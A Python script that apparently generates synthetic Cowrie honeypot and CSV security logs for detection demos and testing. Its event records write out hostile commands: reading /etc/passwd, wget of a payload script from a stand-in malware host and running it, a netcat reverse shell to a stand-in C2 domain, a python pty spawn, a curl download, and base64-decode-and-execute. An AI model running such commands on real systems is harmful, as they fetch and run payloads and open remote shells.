"""Generate synthetic security logs for demo and testing."""

import json
import csv
import random
from datetime import datetime, timedelta
from pathlib import Path
from typing import List, Dict, Any


ATTACKER_IP = "192.168.10.55"
SECONDARY_ATTACKER = "10.0.3.77"
SCANNER_IP = "172.16.4.200"
INTERNAL_TARGETS = [f"10.10.0.{i}" for i in range(1, 20)]
FAKE_USERNAMES = ["root", "admin", "ubuntu", "pi", "oracle", "guest", "test", "deploy"]
SAFE_USERNAMES = ["alice", "bob", "carol"]
C2_DOMAIN = "evil-c2.test"
MALWARE_HOST = "malware-host.test"


def _ts(base: datetime, delta_seconds: int) -> str:
    return (base + timedelta(seconds=delta_seconds)).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def generate_cowrie_jsonl(n_failed: int = 47) -> List[Dict[str, Any]]:
    """Build a realistic Cowrie SSH honeypot session log."""
    base = datetime(2024, 3, 15, 14, 32, 0)
    events: List[Dict[str, Any]] = []
    session = "abc123def456"
    offset = 0

    # Brute-force failed logins
    for i in range(n_failed):
        user = random.choice(FAKE_USERNAMES)
        events.append({
            "eventid": "cowrie.login.failed",
            "timestamp": _ts(base, offset),
            "src_ip": ATTACKER_IP,
            "username": user,
            "password": f"pass{random.randint(100, 999)}",
            "session": session,
            "sensor": "honeypot-01",
            "message": f"Failed login attempt from {ATTACKER_IP} with username '{user}'",
        })
        offset += random.randint(20, 60)

    # Successful login after brute force
    events.append({
        "eventid": "cowrie.login.success",
        "timestamp": _ts(base, offset),
        "src_ip": ATTACKER_IP,
        "username": "root",
        "password": "toor",
        "session": session,
        "sensor": "honeypot-01",
        "message": f"Successful login from {ATTACKER_IP} as root",
    })
    offset += 15

    # Post-compromise commands
    commands = [
        ("id", offset),
        ("uname -a", offset + 8),
        ("ls /etc", offset + 14),
        ("cat /etc/passwd", offset + 22),
        ("whoami", offset + 30),
        (f"wget http://{MALWARE_HOST}/payload.sh", offset + 45),
        ("chmod +x payload.sh", offset + 52),
        ("./payload.sh", offset + 58),
        (f"nc -e /bin/sh {C2_DOMAIN} 4444", offset + 90),
    ]
    for cmd, t in commands:
        events.append({
            "eventid": "cowrie.command.input",
            "timestamp": _ts(base, t),
            "src_ip": ATTACKER_IP,
            "username": "root",
            "input": cmd,
            "session": session,
            "sensor": "honeypot-01",
            "message": f"Command input: {cmd}",
        })

    # Outbound C2 connection
    events.append({
        "eventid": "cowrie.direct-tcpip.request",
        "timestamp": _ts(base, offset + 95),
        "src_ip": ATTACKER_IP,
        "username": "root",
        "dst_ip": C2_DOMAIN,
        "dst_port": 4444,
        "session": session,
        "sensor": "honeypot-01",
        "message": f"Direct TCP/IP connection attempt to {C2_DOMAIN}:4444",
    })

    return events


def generate_synthetic_csv_rows() -> List[Dict[str, str]]:
    """Build ~150 synthetic security event rows for the CSV dataset."""
    base = datetime(2024, 3, 15, 13, 0, 0)
    rows: List[Dict[str, str]] = []
    offset = 0

    def row(src_ip: str, user: str, etype: str, cmd: str, status: str, msg: str) -> Dict[str, str]:
        nonlocal offset
        ts = (base + timedelta(seconds=offset)).strftime("%Y-%m-%d %H:%M:%S")
        offset += random.randint(10, 120)
        return {
            "timestamp": ts,
            "source_ip": src_ip,
            "username": user,
            "event_type": etype,
            "command": cmd,
            "status": status,
            "raw_message": msg,
        }

    # === Attacker 1: full attack chain ===
    for u in ["root", "admin", "ubuntu", "pi", "oracle"]:
        for _ in range(random.randint(5, 12)):
            rows.append(row(ATTACKER_IP, u, "ssh_login", "", "failure",
                            f"Failed SSH login from {ATTACKER_IP} user={u}"))
    rows.append(row(ATTACKER_IP, "root", "ssh_login", "", "success",
                    f"SSH login success from {ATTACKER_IP} user=root"))
    rows.append(row(ATTACKER_IP, "root", "command_exec", "id", "success",
                    f"{ATTACKER_IP} executed: id"))
    rows.append(row(ATTACKER_IP, "root", "command_exec", "uname -a", "success",
                    f"{ATTACKER_IP} executed: uname -a"))
    rows.append(row(ATTACKER_IP, "root", "command_exec", "cat /etc/passwd", "success",
                    f"{ATTACKER_IP} executed: cat /etc/passwd"))
    rows.append(row(ATTACKER_IP, "root", "payload_download",
                    f"wget http://{MALWARE_HOST}/payload.sh", "success",
                    f"{ATTACKER_IP} downloaded payload from {MALWARE_HOST}"))
    rows.append(row(ATTACKER_IP, "root", "command_exec", "chmod +x payload.sh", "success",
                    f"{ATTACKER_IP} chmod +x payload.sh"))
    rows.append(row(ATTACKER_IP, "root", "command_exec", "./payload.sh", "success",
                    f"{ATTACKER_IP} executed payload.sh"))
    rows.append(row(ATTACKER_IP, "root", "c2_connection",
                    f"nc -e /bin/sh {C2_DOMAIN} 4444", "success",
                    f"{ATTACKER_IP} outbound C2 to {C2_DOMAIN}:4444"))

    # === Attacker 2: brute force only, no success ===
    for u in FAKE_USERNAMES:
        for _ in range(random.randint(3, 8)):
            rows.append(row(SECONDARY_ATTACKER, u, "ssh_login", "", "failure",
                            f"Failed SSH login from {SECONDARY_ATTACKER} user={u}"))

    # === Scanner: port scan behavior ===
    for target in INTERNAL_TARGETS:
        rows.append(row(SCANNER_IP, "", "network_scan", "",
                        "unknown",
                        f"Connection attempt from {SCANNER_IP} to {target}:22"))

    # === Privilege escalation attempt ===
    priv_ip = "10.5.5.5"
    rows.append(row(priv_ip, "alice", "ssh_login", "", "success",
                    f"SSH login success {priv_ip} user=alice"))
    rows.append(row(priv_ip, "alice", "command_exec", "sudo su -", "failure",
                    f"{priv_ip} alice tried sudo su"))
    rows.append(row(priv_ip, "alice", "command_exec", "python -c 'import pty; pty.spawn(\"/bin/sh\")'",
                    "success", f"{priv_ip} python pty spawn"))

    # === Lateral movement ===
    lateral_ip = "10.20.0.5"
    for target in ["10.10.0.1", "10.10.0.2", "10.10.0.3", "10.10.0.4", "10.10.0.5"]:
        rows.append(row(lateral_ip, "svc_account", "ssh_login", "", "success",
                        f"Lateral: {lateral_ip} → {target} via SSH"))
        rows.append(row(lateral_ip, "svc_account", "command_exec", "id", "success",
                        f"{lateral_ip} id on {target}"))

    # === Benign traffic (noise) ===
    benign_ips = ["10.1.1.10", "10.1.1.11", "10.1.1.12"]
    for ip in benign_ips:
        for user in SAFE_USERNAMES:
            rows.append(row(ip, user, "ssh_login", "", "success",
                            f"Normal login {ip} user={user}"))
            rows.append(row(ip, user, "command_exec", "ls", "success",
                            f"{ip} routine ls"))
            rows.append(row(ip, user, "command_exec", "git pull", "success",
                            f"{ip} git pull"))

    # === Additional payload download variant (curl) ===
    curl_ip = "192.168.20.100"
    rows.append(row(curl_ip, "deploy", "ssh_login", "", "success",
                    f"SSH login {curl_ip} user=deploy"))
    rows.append(row(curl_ip, "deploy", "command_exec",
                    f"curl -O http://{C2_DOMAIN}/update.elf",
                    "success", f"{curl_ip} curl download .elf from {C2_DOMAIN}"))
    rows.append(row(curl_ip, "deploy", "command_exec",
                    "base64 -d encoded_payload > /tmp/x && chmod +x /tmp/x && /tmp/x",
                    "success", f"{curl_ip} base64 decode and exec"))

    return rows


def write_sample_logs(output_dir: Path) -> None:
    """Write both sample log files to disk."""
    output_dir.mkdir(parents=True, exist_ok=True)

    jsonl_path = output_dir / "cowrie_sample.jsonl"
    with open(jsonl_path, "w", encoding="utf-8") as f:
        for event in generate_cowrie_jsonl():
            f.write(json.dumps(event) + "\n")
    print(f"Written {jsonl_path}")

    csv_path = output_dir / "synthetic_security_events.csv"
    rows = generate_synthetic_csv_rows()
    with open(csv_path, "w", newline="", encoding="utf-8") as f:
        writer = csv.DictWriter(f, fieldnames=rows[0].keys())
        writer.writeheader()
        writer.writerows(rows)
    print(f"Written {csv_path} ({len(rows)} rows)")


if __name__ == "__main__":
    from src.config import SAMPLE_LOGS_DIR
    write_sample_logs(SAMPLE_LOGS_DIR)
